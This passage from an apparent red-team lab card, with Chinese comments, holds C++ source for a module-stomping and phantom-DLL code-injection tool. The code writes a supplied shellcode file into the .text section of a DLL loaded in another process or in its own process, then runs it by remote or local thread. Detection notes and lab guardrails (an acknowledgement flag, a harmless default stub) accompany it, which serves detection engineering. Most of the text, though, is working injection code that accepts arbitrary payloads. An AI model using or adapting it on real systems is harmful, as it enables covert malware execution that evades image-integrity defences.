                              L"\\system32\\wininit.exe",L"\\system32\\services.exe",L"\\system32\\winlogon.exe"};
        for(const wchar_t* b:bad) if(low.find(b)!=std::wstring::npos){ log_fail(1,"E_ARG","load.fail","critical system process rejected"); return 1; }
    }
// IsWow64Process2 分别检查目标与注入器；必须两者均为原生 AMD64（processMachine 与 nativeMachine 都是 AMD64）。
    USHORT pm=0,nm=0,sp=0,sn=0;
    if(!IsWow64Process2(h,&pm,&nm)){ DWORD e=GetLastError(); log_win("ERROR","arch.fail",e,"IsWow64Process2(target) failed"); return wrc(e); }
    if(!IsWow64Process2(GetCurrentProcess(),&sp,&sn) || pm!=IMAGE_FILE_MACHINE_AMD64 || sp!=IMAGE_FILE_MACHINE_AMD64 ||
       nm!=IMAGE_FILE_MACHINE_AMD64 || sn!=IMAGE_FILE_MACHINE_AMD64){
        log_fail(3,"E_VERIFY","arch.fail","injector and target must be native AMD64"); return 3; }
    log_line("INFO","arch.ok",0,"injector and target are native AMD64");
// 远程写 DLL 绝对路径：VirtualAllocEx 分配宽字符串长度（含 NUL），WriteProcessMemory 写入并核对字节数。
    // 远程写 DLL 路径并远线程调用 LoadLibraryW（产生 Sysmon 7 ImageLoaded 与 8 CreateRemoteThread）。
    std::wstring path=o.dll; DWORD pb=DWORD((path.size()+1)*sizeof(wchar_t)), bw=0;
    LPVOID rp=VirtualAllocEx(h,nullptr,pb,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
    if(!rp){ DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"VirtualAllocEx for DLL path failed"); return wrc(e); }
    if(!WriteProcessMemory(h,rp,path.c_str(),pb,&bw) || bw!=pb){
        DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"WriteProcessMemory DLL path failed"); VirtualFreeEx(h,rp,0,MEM_RELEASE); return wrc(e); }
// 通过 remote_call 在目标调用 LoadLibraryW；失败或超时时，仅当加载线程已退出才释放远程路径内存，避免踩踏仍在执行的代码。
    DWORD lc=0; int lrc=remote_call(h,"LoadLibraryW",reinterpret_cast<uintptr_t>(rp),o.wait,lc);
    if(lrc!=0){ log_fail(lrc,lrc==2?"E_TIMEOUT":"E_INTERNAL","load.fail","remote LoadLibraryW failed or timed out");
        if(lc!=STILL_ACTIVE) VirtualFreeEx(h,rp,0,MEM_RELEASE); return lrc; } // 加载线程未退出时不释放路径
    VirtualFreeEx(h,rp,0,MEM_RELEASE);
    log_line("INFO","load.ok",0,"remote LoadLibraryW returned; resolving module base via PEB Ldr");
// 不用 GetExitCodeThread 回传 HMODULE（x64 下 32 位 DWORD 会截断地址），改为动态解析 ntdll!NtQueryInformationProcess。
    // 不用 GetExitCodeThread 回传 HMODULE：x64 下 32 位 DWORD 会截断地址，改为枚举 PEB Ldr。
    HMODULE nt=GetModuleHandleW(L"ntdll.dll");
    auto qip=nt?reinterpret_cast<LONG(WINAPI*)(HANDLE,ULONG,PVOID,ULONG,PULONG)>(GetProcAddress(nt,"NtQueryInformationProcess")):nullptr;
    if(!qip){ log_fail(3,"E_VERIFY","ldr.miss","NtQueryInformationProcess unavailable"); return 3; }
// 查询 ProcessBasicInformation(=0) 获取 PebBaseAddress；NTSTATUS 负值或 PEB 为空则记 ldr.miss 并退出 2。
    PBI pbi={}; ULONG rl=0; LONG st=qip(h,0,&pbi,sizeof(pbi),&rl);
    if(st<0 || !pbi.peb){ log_fail(2,"E_INTERNAL","ldr.miss","NtQueryInformationProcess failed",DWORD(st)); return 2; }
// 枚举目标 PEB Ldr 按 o.dll 绝对路径匹配 DllBase；未找到记 ldr.miss 并退出 3(E_VERIFY)，此时未改写代码页。
    uintptr_t mb=0;
    if(!peb_module(h,reinterpret_cast<uintptr_t>(pbi.peb),o.dll,mb)){
        log_fail(3,"E_VERIFY","ldr.miss","decoy module not found in target PEB Ldr"); return 3; }
    log_line("INFO","ldr.found",0,"module base located via PEB Ldr enumeration");
// 远程读取目标模块 PE 头与 .text 节，并与磁盘 decoy 的 rva/rsz 对照，不一致按 E_VERIFY(3) 拒绝。
    PE pem={}; std::string why; RCtx rc{h,0};
    if(!parse_pe_mem(read_rem,&rc,mb,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","target module PE differs from decoy file: "+why); return 3; }
// --trigger export 时经 export_remote 解析目标导出 RVA 并拒绝转发导出，失败退出 3。
    uint32_t rva=pem.rva;
    if(o.trig=="export") { DWORD e=0;
        if(!export_remote(h,mb,pem,o.exp,rva,why,e)){ log_fail(3,"E_VERIFY","decoy.parsed","export resolve failed: "+why,e); return 3; } }
// 核对触发 RVA 与桩长度均落在目标 .text 可用范围内，并计算页对齐写入区间与磁盘 .text 哈希基线。
    uint64_t end=uint64_t(pem.rva)+pem.usable;
    if(rva<pem.rva || uint64_t(rva)+sc.size()>end){ log_fail(3,"E_VERIFY","write.fail","payload exceeds target .text usable range"); return 3; }
    uintptr_t at=mb+rva, reg=0; size_t rlen=0; page_region(at,sc.size(),reg,rlen);
    std::string disk=sha256(dll.data()+pef.rptr,pef.usable);
// 先读取目标 .text 全段计算写入前内存哈希，确认与磁盘一致后记录 image.hash.before。
    std::vector<uint8_t> before(pem.usable);
    if(!read_rem(mb+pem.rva,before.data(),before.size(),&rc)){ log_win("ERROR","write.fail",rc.err,"ReadProcessMemory .text failed"); return wrc(rc.err); }
    log_line("INFO","image.hash.before",0,"target image code page matches disk: mem="+sha256(before.data(),before.size()).substr(0,8)+" disk="+disk.substr(0,8));
// VirtualProtectEx 切页到 PAGE_READWRITE；Guard 记录 oldp，并通过 ReadProcessMemory 保存页对齐区域原字节。
    DWORD oldp=0;
    if(!VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,PAGE_READWRITE,&oldp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtectEx RW failed"); return wrc(e); }
    Guard g{h,reg,rlen,oldp,{},false}; g.saved.resize(rlen);
// 保存原字节失败时立即把页保护恢复为 oldp 并返回 wrc(e)，避免目标页停留在 RW 状态。
    if(!read_rem(reg,g.saved.data(),rlen,&rc)){ DWORD e=rc.err, tmp=0; VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,oldp,&tmp); log_win("ERROR","write.fail",e,"save original region failed"); return wrc(e); }
    g.armed = true;
// 校验原保护可执行后 WriteProcessMemory 写桩并核对实际写入字节数，失败由 Guard 恢复原字节与保护。
    if(!exec_prot(oldp)){ log_fail(3,"E_VERIFY","protect.fail","target .text original protection is not executable"); return 3; }
    DWORD w=0;
    if(!WriteProcessMemory(h,reinterpret_cast<LPVOID>(at),sc.data(),DWORD(sc.size()),&w) || w!=sc.size()){
        DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"WriteProcessMemory stub failed"); return wrc(e); }
    log_line("INFO","write.ok",0,"stub written into target .text","",(long long)w);
// 刷新目标进程指令缓存（失败仅告警不中止），再降保护到 PAGE_EXECUTE_READ(0x20) 并记录 protect.ok。
    if(!FlushInstructionCache(h,reinterpret_cast<LPCVOID>(at),sc.size()))
        log_line("WARN","flush.warn",0,"FlushInstructionCache failed",ec("E_INTERNAL","FlushInstructionCache",GetLastError()));
    else log_line("INFO","flush.ok",0,"target instruction cache flushed");
    DWORD tmp=0;
    if(!VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,PAGE_EXECUTE_READ,&tmp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtectEx RX failed"); return wrc(e); }
    log_line("INFO","protect.ok",0,"target protection changed: RW -> PAGE_EXECUTE_READ (0x20)");
// 读取目标 .text 计算写入后哈希并记录 image.hash.mismatch，体现内存代码页与磁盘文件 diverged。
    std::vector<uint8_t> after(pem.usable);
    if(read_rem(mb+pem.rva,after.data(),after.size(),&rc))
        log_line("INFO","image.hash.mismatch",0,"target image code page diverges from disk: mem="+sha256(after.data(),after.size()).substr(0,8)+" disk="+disk.substr(0,8));
// CreateRemoteThread 以改写后的入口地址（.text 起点或导出 RVA）与同地址参数启动远程线程。
    HANDLE t=CreateRemoteThread(h,nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
    if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateRemoteThread at stomped .text failed"); return wrc(e); }
    log_line("INFO","thread.created",0,"remote thread created at stomped .text");
// 等待 o.wait 毫秒；超时且 GetExitCodeThread 为 STILL_ACTIVE 时解除 Guard（不恢复执行中代码页）并返回 2(E_TIMEOUT)。
    DWORD wt=WaitForSingleObject(t,o.wait), tc=0;
    if(wt==WAIT_TIMEOUT && GetExitCodeThread(t,&tc) && tc==STILL_ACTIVE) {
        log_line("WARN","thread.wait",2,"remote thread still active; skip restore and unload","E_TIMEOUT");
        g.disarm(); CloseHandle(t); return 2;
    }
// WaitForSingleObject 失败记 ERROR 退出 2；正常结束读取退出码（非 0 记 WARN，仍继续清理）。
    if(wt==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
    GetExitCodeThread(t,&tc); CloseHandle(t);
    log_line(tc==0?"INFO":"WARN","thread.exited",0,"remote thread exited: code="+hex32(tc));
// Guard::restore 恢复目标原字节与原保护；失败记 cleanup.restored ERROR 并返回 2。
    std::string why2;
    if(!g.restore(why2)){ log_fail(2,"E_INTERNAL","cleanup.restored",why2); return 2; }
    log_line("INFO","cleanup.restored",0,"target original bytes and protection restored");
// 默认经 remote_call 在目标调用 FreeLibrary 卸载诱饵 DLL（--keep-decoy 时保留）；失败仅 WARN 不影响主返回码。
    if(!o.keep) { DWORD fc=0; int fr=remote_call(h,"FreeLibrary",mb,o.wait,fc);
        log_line(fr==0?"INFO":"WARN","remote.free.ok",fr,"remote FreeLibrary completed or failed",fr?"E_INTERNAL":""); }
    return 0;
}

```
条件：条件：见卡头前提；本段另需 `<TARGET_PID>` 为同架构自建 AMD64 测试进程且非 PPL/受保护进程，具备 `PROCESS_QUERY_INFORMATION`/`PROCESS_VM_READ`/`PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION`/`PROCESS_CREATE_THREAD` 权限；远程模块 `.text` 原保护可执行且桩长度不超可用范围。
检测/噪声：检测/噪声：产生 Sysmon 10 `ProcessAccess`（GrantedAccess=0x143A）、远程 `LoadLibraryW` 的 Sysmon 7/8、PEB 读取与内存写入、第二次 `CreateRemoteThread`（事件 8 中 StartAddress 落在模块内而 StartFunction 通常缺失）、ETW-TI 可观察的保护切换与 `NtQueryInformationProcess`；启用 ACG/HVCI/CFG/CET 的目标可能阻断。

### 13. Phantom DLL 对照分支（run_phantom）

`run_phantom` 执行「先改磁盘、再加载」对照：创建靶场目录并复制诱饵 DLL → `LoadLibraryW(副本)` 解析 `.text` 并可选记录导出 RVA → `FreeLibrary` 且 `GetModuleHandleW` 确认为空 → 在文件解锁状态改写磁盘副本 `.text` 并计算新旧哈希 → `LoadLibraryW(同一路径)` 重载 → 校验内存 `.text` 等于新磁盘且不同于原 DLL（排除映像节缓存命中）→ `CreateThread` 或导出调用触发 → `FreeLibrary` 并删除副本。成功返回 0；缓存/哈希不符或范围越界返回 3（`E_VERIFY`），超时且线程活跃返回 2（`E_TIMEOUT`），其余按权限/内部错误返回 2/4。

```cpp
// ModuleStomping.cpp 第 13/14 段：Phantom DLL 对照分支（run_phantom）
// run_phantom：Phantom DLL 对照。输入 o、桩 sc、原 DLL 字节 dll 与磁盘 PE pef；返回 0/1/2/3/4。
// 先创建靶场目录（已存在时忽略）并复制诱饵 DLL 到 o.lab\<basename>，记录原文件 SHA-256 前 8 位。
// Phantom DLL 对照：复制自备 DLL → LoadLibraryW → FreeLibrary → 改磁盘副本 .text →
// 重新 LoadLibraryW 同一路径 → 校验内存==新磁盘!=原 DLL → 触发 → FreeLibrary + 删副本。
static int run_phantom(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
    CreateDirectoryW(o.lab.c_str(),nullptr); // 已存在时忽略 ERROR_ALREADY_EXISTS
    std::wstring cp = o.lab + L"\\" + basename(o.dll);
    if(!CopyFileW(o.dll.c_str(),cp.c_str(),FALSE)){ DWORD e=GetLastError(); log_win("ERROR","phantom.copy",e,"CopyFileW to lab dir failed"); return wrc(e); }
    log_line("INFO","phantom.copy",0,"decoy copied to lab working dir: sha256="+sha256(dll.data(),dll.size()).substr(0,8));
// 首次 LoadLibraryW(副本) 建立基线模块；失败时删除副本并按 wrc 返回 2/4。
    HMODULE m1=LoadLibraryW(cp.c_str());
    if(!m1){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"initial LoadLibraryW(lab copy) failed"); DeleteFileW(cp.c_str()); return wrc(e); }
// 解析已加载副本的 .text 并与原 DLL 的 rva/rsz 对照；不符则 FreeLibrary、删副本并返回 3(E_VERIFY)。
    uintptr_t b1=reinterpret_cast<uintptr_t>(m1); PE pem={}; std::string why;
    if(!parse_pe_mem(read_local,nullptr,b1,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","lab copy PE parse failed: "+why); FreeLibrary(m1); DeleteFileW(cp.c_str()); return 3; }
// --trigger export 时在卸载前用 GetProcAddress 记录导出 RVA，避免卸载后再解析磁盘导出表；未找到返回 1(E_NOT_FOUND)。
    uint32_t rva=pef.rva;
    if(o.trig=="export") { // 卸载前用 GetProcAddress 记录导出 RVA，避免再解析磁盘导出表
        FARPROC fp=GetProcAddress(m1,o.exp.c_str());
        if(!fp){ log_fail(1,"E_NOT_FOUND","decoy.parsed","export not found in lab copy"); FreeLibrary(m1); DeleteFileW(cp.c_str()); return 1; }
        rva=uint32_t(reinterpret_cast<uintptr_t>(fp)-b1);
    }
// FreeLibrary 后以 GetModuleHandleW 确认模块已卸载，否则说明仍有残留引用，删副本退出 3 防止重载命中旧映像。
    FreeLibrary(m1);
    if(GetModuleHandleW(cp.c_str())!=nullptr){
        log_fail(3,"E_VERIFY","phantom.unload","module still referenced after FreeLibrary"); DeleteFileW(cp.c_str()); return 3; }
    log_line("INFO","phantom.unload",0,"lab copy unloaded; disk file unlocked for rewrite");
// 计算触发点相对 .text 起点的偏移 insec，校验桩与偏移均不越 .text 原始字节及副本文件末尾。
    uint32_t insec=rva-pef.rva;
    if(rva<pef.rva || uint64_t(insec)+sc.size()>pef.rsz || uint64_t(pef.rptr)+insec+sc.size()>dll.size()){
        log_fail(3,"E_VERIFY","write.fail","payload exceeds .text raw range in lab copy"); DeleteFileW(cp.c_str()); return 3; }
// 关键差异：在文件解锁状态下改写磁盘副本字节，不调用 VirtualProtect 修改已加载页；写失败按 wrc 返回 2/4 并删副本。
    // 关键差异：在文件解锁状态改写磁盘副本，不调用 VirtualProtect 修改已加载页。
    std::vector<uint8_t> patched=dll; memcpy(patched.data()+pef.rptr+insec,sc.data(),sc.size());
    DWORD we=0;
    if(!write_all(cp,patched,we)){ int rc=wrc(we); log_fail(rc,wshort(we),"write.fail","lab copy disk rewrite failed",we); DeleteFileW(cp.c_str()); return rc; }
// 分别计算原 DLL 与改写后副本的 .text 哈希，记录 phantom.reload 以便与重载后的内存哈希对照。
    std::string oldt=sha256(dll.data()+pef.rptr,pef.usable), newt=sha256(patched.data()+pef.rptr,pef.usable);
    log_line("INFO","phantom.reload",0,"lab copy disk changed: old_text="+oldt.substr(0,8)+" new_text="+newt.substr(0,8));
// 第二次 LoadLibraryW 同一路径使镜像带着新磁盘内容进入 PEB 模块列表；ModGuard 接管句柄以便后续卸载。
    HMODULE m2=LoadLibraryW(cp.c_str());
    if(!m2){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"second LoadLibraryW(lab copy) failed"); DeleteFileW(cp.c_str()); return wrc(e); }
    ModGuard mg{m2,false}; uintptr_t b2=reinterpret_cast<uintptr_t>(m2);
// 校验内存 .text 的桩字节一致、内存哈希等于新磁盘哈希且不等于原 DLL 哈希；命中旧缓存或不符记 phantom.verified ERROR 退出 3。
    std::string mt=sha256(reinterpret_cast<const void*>(b2+pef.rva),pef.usable);
    if(memcmp(reinterpret_cast<const void*>(b2+rva),sc.data(),sc.size())!=0 || mt==oldt || mt!=newt){
        log_line("ERROR","phantom.verified",3,"cached section or hash mismatch: mem="+mt.substr(0,8),"E_VERIFY"); return 3; }
    log_line("INFO","phantom.verified",0,"reloaded MEM_IMAGE equals changed disk and differs from original decoy");
// thread 触发：CreateThread 以副本入口与同地址参数启动；超时且 STILL_ACTIVE 时解除 mg 清理守卫并返回 2(E_TIMEOUT)。
    uintptr_t at=b2+rva;
    if(o.trig=="thread") {
        HANDLE t=CreateThread(nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
        if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateThread at Phantom entry failed"); return wrc(e); }
        DWORD w=WaitForSingleObject(t,o.wait), code=0;
        if(w==WAIT_TIMEOUT && GetExitCodeThread(t,&code) && code==STILL_ACTIVE){
            log_line("WARN","thread.wait",2,"Phantom thread still active; skip unload and delete","E_TIMEOUT");
            mg.keep=true; CloseHandle(t); return 2;
        }
// WaitForSingleObject 失败记 ERROR 退出 2；正常结束读取退出码（非 0 记 WARN）。
        if(w==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
        GetExitCodeThread(t,&code); CloseHandle(t);
        log_line(code==0?"INFO":"WARN","thread.exited",0,"Phantom thread exited: code="+hex32(code));
// export 触发：直接调用导出入口，CFG/CET 可能阻断该间接调用。
    } else { reinterpret_cast<void (__stdcall*)()>(at)(); log_line("INFO","thread.exited",0,"Phantom export stub returned"); }
// 显式卸载副本并清空 mg.h 避免重复 FreeLibrary；随后删除靶场副本，删除失败记 WARN 但不改变返回码。
    mg.h=nullptr; FreeLibrary(m2);
    if(DeleteFileW(cp.c_str())) log_line("INFO","phantom.cleaned",0,"lab copy removed");
    else log_line("WARN","phantom.cleaned",2,"lab copy deletion failed",ec("E_INTERNAL","DeleteFileW",GetLastError()));
    return 0;
}

```
条件：条件：见卡头前提；本段仅本进程执行（`--mode phantom` 与跨进程互斥），另需靶场工作目录可写、副本文件可删；桩必须落在副本 `.text` 的原始字节范围内。
检测/噪声：检测/噪声：产生靶场副本文件写入（Sysmon 11）、同一路径短时两次 Sysmon 7 `ImageLoaded` 且两次 `Hashes` 不同、以及 `CreateThread`；不调用 `VirtualProtect`，内存 `.text` 哈希与当前磁盘一致，但相对原 DLL 哈希与签名基线漂移。

### 14. 程序入口、自检分派与异常兜底（wmain）

`wmain` 先调用 `parse_cli` 与 `resolve` 完成配置合并，处理 `--help` 打印用法后退出 0，输出 `config.loaded` 摘要，再读取桩与诱饵 DLL、解析 `.text` 并输出 `decoy.parsed`。`--selftest` 只校验桩长度并输出 `selftest.ok` 退出 0，不加载 DLL、不打开进程；其余按 `--mode phantom`/`--pid` 分派到 `run_phantom`/`run_remote`/`run_local`，未捕获异常兜底写 `fatal` 并退出 2（`E_INTERNAL`）。

```cpp
// ModuleStomping.cpp 第 14/14 段：程序入口、自检分派与异常兜底（wmain）
// wmain：宽字符入口。调用 parse_cli/resolve 合并配置，读取并校验两个自备文件，分派自检或三条执行路径。
// 返回 0 成功（含 --help/--selftest），1/2/3/4 为配置、运行期、校验或权限失败；异常兜底退出 2。
// 使用 wmain 而非 main，确保非 ASCII 路径与宽字符 API 不经 ANSI 代码页转换而丢失字符。
int wmain(int argc, wchar_t** argv) {
    Cli c={}; int rc=parse_cli(argc,argv,c); if(rc) return rc;
// --help：打印用法后退出 0，不校验路径、不读取文件、不加载 DLL。
    if(c.help){ fputs("ModuleStomping (R-C2X-24): --mode stomp|phantom --trigger thread|export --decoy <DECOY_DLL> --shellcode <SHELLCODE_FILE> [--pid <TARGET_PID>] --lab-ack [--selftest] [--config <CONFIG_FILE>]\n",stderr); return 0; }
// resolve 完成四层配置合并与护栏校验；随后输出 config.loaded 摘要（不含配置原文与凭据）。
    Opt o={}; rc=resolve(c,o); if(rc) return rc;
    log_line("INFO","config.loaded",0,"config loaded: mode="+o.mode+" trigger="+o.trig+" pid="+std::to_string(o.pid)+" wait_ms="+std::to_string(o.wait)+" log_level="+o.lvl);
// 读取桩文件：不存在归 1(E_NOT_FOUND)，空/超限归 3(E_VERIFY)，读取 I/O 或权限错误由 wrc 归 2/4。
    std::vector<uint8_t> sc, dll; DWORD err=0;
    if(!read_all(o.sc,MAX_SC,sc,err)){
        int r=(err==ERROR_FILE_NOT_FOUND||err==ERROR_PATH_NOT_FOUND)?1:wrc(err);
        log_fail(r,r==1?"E_NOT_FOUND":wshort(err),"payload.load","shellcode load failed",err); return r; }
    log_line("INFO","payload.loaded",0,"shellcode loaded","",(long long)sc.size());
// 读取诱饵 DLL：上限 MAX_DLL(64 MiB)，错误分类同桩文件；随后用 parse_pe 定位 .text 并输出哈希前 8 位。
    if(!read_all(o.dll,MAX_DLL,dll,err)){
        int r=(err==ERROR_FILE_NOT_FOUND||err==ERROR_PATH_NOT_FOUND)?1:wrc(err);
        log_fail(r,r==1?"E_NOT_FOUND":wshort(err),"decoy.load","decoy DLL load failed",err); return r; }
    PE pe={}; std::string why;
    if(!parse_pe(dll,dll.size(),".text",pe,why)){ log_fail(3,"E_VERIFY","decoy.parsed","decoy PE parse failed: "+why); return 3; }
    log_line("INFO","decoy.parsed",0,"PE section .text rva="+hexu(pe.rva)+" usable="+hexu(pe.usable)+
             " text_sha256="+sha256(dll.data()+pe.rptr,pe.usable).substr(0,8));
// --selftest：只额外校验桩长度不超过 .text usable，输出 selftest.ok 退出 0；不加载 DLL、不打开进程。
    if(o.self) {
        if(sc.size()>pe.usable){ log_fail(3,"E_VERIFY","selftest.ok","payload exceeds .text usable size"); return 3; }
        log_line("INFO","selftest.ok",0,"selftest passed: config, files and PE section verified; no DLL loaded, no process touched"); return 0;
    }
// try 分派三条路径：phantom 优先、其次显式 pid 的跨进程、否则本进程 stomp；
// std::exception 与未知异常兜底写 fatal(E_INTERNAL) 并退出 2，避免未处理异常直接终止。
// 三条路径内部的日志、守卫恢复与超时清理均已在各自函数完成，此处不再重复释放句柄或路径内存。
    try {
        if(o.mode=="phantom") return run_phantom(o,sc,dll,pe);
        if(o.xproc) return run_remote(o,sc,dll,pe);
        return run_local(o,sc,dll,pe);
    } catch(const std::exception& e) { log_line("ERROR","fatal",2,std::string("unexpected exception: ")+e.what(),"E_INTERNAL"); return 2; }
      catch(...) { log_line("ERROR","fatal",2,"unexpected non-standard exception","E_INTERNAL"); return 2; }
}
```
条件：条件：见卡头前提；本段另需 `<SHELLCODE_FILE>` 存在且 1 B–16 MiB、`<DECOY_DLL>` 存在且 ≤64 MiB 并为含 `.text` 的 AMD64 PE32+；正式执行须先通过 `--lab-ack` 确认靶场授权。
检测/噪声：检测/噪声：工具进程启动会产生 Sysmon 1/4688 记录（命令行含路径与选项）；`stderr` 上的 JSON Lines 事件可与 Sysmon 7/8/10/11 对齐；`--help`、`--selftest` 与参数错误分支不加载 DLL、不打开目标进程。

## 预期行为与失败分支

正常链路（本进程 stomp）：解析配置与两个文件 → 解析 `<DECOY_DLL>` 的 `.text`（`decoy.parsed`）→ 校验 `--lab-ack` 与非系统目录 → `LoadLibraryW`（`load.ok`）→ 用已加载模块 PE 头与磁盘 PE 头对照节范围 → 记录 `image.hash.before`（内存与磁盘一致）→ `VirtualProtect(页对齐区域, PAGE_READWRITE)` 并保存原字节与原保护 → `memcpy` 写入 → `FlushInstructionCache` → `VirtualProtect(PAGE_EXECUTE_READ)` → 记录 `image.hash.mismatch` → `CreateThread` 或调用导出 → 等待线程退出 → 恢复原字节与原保护（`cleanup.restored`）→ `FreeLibrary`。无害桩 `31 C0 C3` 预期线程退出码 `0x0`。

正常链路（跨进程 stomp）：`OpenProcess`（掩码 `0x143A`）→ 关键进程名与 `IsWow64Process2` AMD64 校验 → `VirtualAllocEx` + `WriteProcessMemory` 写 DLL 绝对路径 → `CreateRemoteThread(LoadLibraryW)`（`load.ok`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 取 PEB → `peb_module` 枚举 `InLoadOrderModuleList` 按 `FullDllName` 定位 `DllBase`（`ldr.found`）→ `ReadProcessMemory` 解析目标 `.text` 并核对磁盘 PE → `VirtualProtectEx(RW)` → `WriteProcessMemory` → `FlushInstructionCache` → `VirtualProtectEx(PAGE_EXECUTE_READ)` → `CreateRemoteThread` 于 `DllBase + .text RVA`（或导出 RVA）→ 等待退出 → 恢复原字节与原保护 → 可选远程 `FreeLibrary`。

正常链路（Phantom DLL）：复制 `<DECOY_DLL>` 到靶场工作目录并算原哈希 → `LoadLibraryW(副本)` 并解析 `.text`、记录导出 RVA → `FreeLibrary` 且 `GetModuleHandleW` 确认为空 → 改写副本磁盘 `.text` 目标区域并算新哈希 → `LoadLibraryW(同一路径)` 重载 → 校验内存 `.text` 哈希等于新磁盘哈希且不等于原 DLL 哈希（`phantom.verified`）→ `CreateThread`/导出触发 → `FreeLibrary` 并删除靶场副本。此路径不调用 `VirtualProtect` 改内存页保护。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess` 返回 `ERROR_ACCESS_DENIED`，含 PPL/受保护进程；或文件读写被拒） | 记 `load.fail`/`write.fail`，未改动目标，关闭句柄退出 | 4 | `E_PERM` |
| 目标 PID 非法：CLI `--pid 0/4/当前 PID` 或非十进制；`<DECOY_DLL>` 在系统目录；缺 `--lab-ack`；未知参数或缺值 | 校验阶段拒绝，不打开进程、不加载 DLL | 1 | `E_ARG`（`fatal`） |
| `CSKF_TARGET_PID=abc`、JSON `target_pid` 为字符串或小数 | 按 D02 数值/类型校验失败，记 `fatal` | 3 | `E_VERIFY` |
| JSON 空文件、超 1 MiB、BOM、非 UTF-8、语法错误、重复键、顶层非对象、显式 `--config` 不存在 | 配置层拒绝；显式配置不存在记 1，其余记 3 | 1/3 | `E_ARG`/`E_JSON` |
| shellcode 文件不存在 / 空文件 / 超 16 MiB / 读取 I/O 错误 | `payload.load` 拒绝；不存在归 1，空或超限归 3，I/O 错误归 2 | 1/2/3 | `E_NOT_FOUND`/`E_VERIFY`/`E_INTERNAL` |
| DLL 非 PE32+ AMD64、`.text` 未找到、`VirtualAddress + 节长度 > SizeOfImage`、`PointerToRawData + SizeOfRawData > 文件大小`、载荷超过 `usable` | `decoy.parsed`/`write.fail` 拒绝，不加载 DLL | 3 | `E_VERIFY` |
| 已加载模块节信息与磁盘 `<DECOY_DLL>` 不符（同名不同内容或缓存命中） | `decoy.parsed` 拒绝，守卫恢复/卸载 | 3 | `E_VERIFY` |
| `VirtualProtect(Ex)` 到 `PAGE_READWRITE` 或 `PAGE_EXECUTE_READ` 失败；原保护不可执行 | 未写或写后失败均由 `Guard` 恢复原字节与原保护；拒绝访问归 4，其余归 2，原保护不可执行归 3 | 2/3/4 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `LoadLibraryW`/`CreateRemoteThread(LoadLibraryW)` 失败或超时 | 记 `load.fail`；加载线程仍在运行时不释放远程路径内存，退出 2 | 2/4 | `E_TIMEOUT`/`E_PERM`/`E_INTERNAL` |
| PEB 模块枚举未找到 `<DECOY_DLL>` 或 `NtQueryInformationProcess` 失败 | `ldr.miss`；未改写目标代码页 | 2/3 | `E_VERIFY`/`E_INTERNAL` |
| `--trigger export` 导出不存在、为转发导出或 RVA 超出 `.text` 可用范围 | `decoy.parsed`/`write.fail`；跨进程模式仍可恢复保护并卸载远程 DLL | 1/3 | `E_NOT_FOUND`/`E_VERIFY` |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn` 并继续；CPU 可能执行旧缓存指令，需在靶场复核 | 不改变主流程 | `WARN` |
| 等待超时且 `GetExitCodeThread == STILL_ACTIVE` | 解除 `Guard`（不恢复正在执行的代码页）与 `ModGuard`（不卸载）；跨进程模式也不远程 `FreeLibrary`；记 `thread.wait` 与 `cleanup.skip` | 2 | `E_TIMEOUT` |
| 线程退出码非 0、目标崩溃（如非法桩或 CFG/CET/ACG 拦截） | 若线程已结束则恢复字节与保护并退出 0，记 `thread.exited` WARN；若目标已退出导致恢复失败记 `cleanup.restored` ERROR 并退出 2 | 0/2 | `E_OK`（`WARN`）/`E_INTERNAL` |
| Phantom 分支 `FreeLibrary` 后 `GetModuleHandleW` 非空、或重载后哈希命中旧值 | `phantom.unload`/`phantom.verified` 拒绝；删靶场副本退出 3（映像节对象缓存或残留引用） | 3 | `E_VERIFY` |
| Phantom 分支靶场副本写入被拒或重载失败 | `write.fail`/`load.fail` 记错误并尝试删除副本 | 2/4 | `E_PERM`/`E_INTERNAL` |
| `--selftest` | 只做配置合并、两个文件读取、`.text` 解析与长度校验；不调用 `LoadLibraryW`、不打开进程 | 0/3 | `selftest.ok`/`E_VERIFY` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；`--log-level ERROR` 时成功流程 `stderr` 无输出但退出码仍为 0 | — | — |

## 对应检测观测

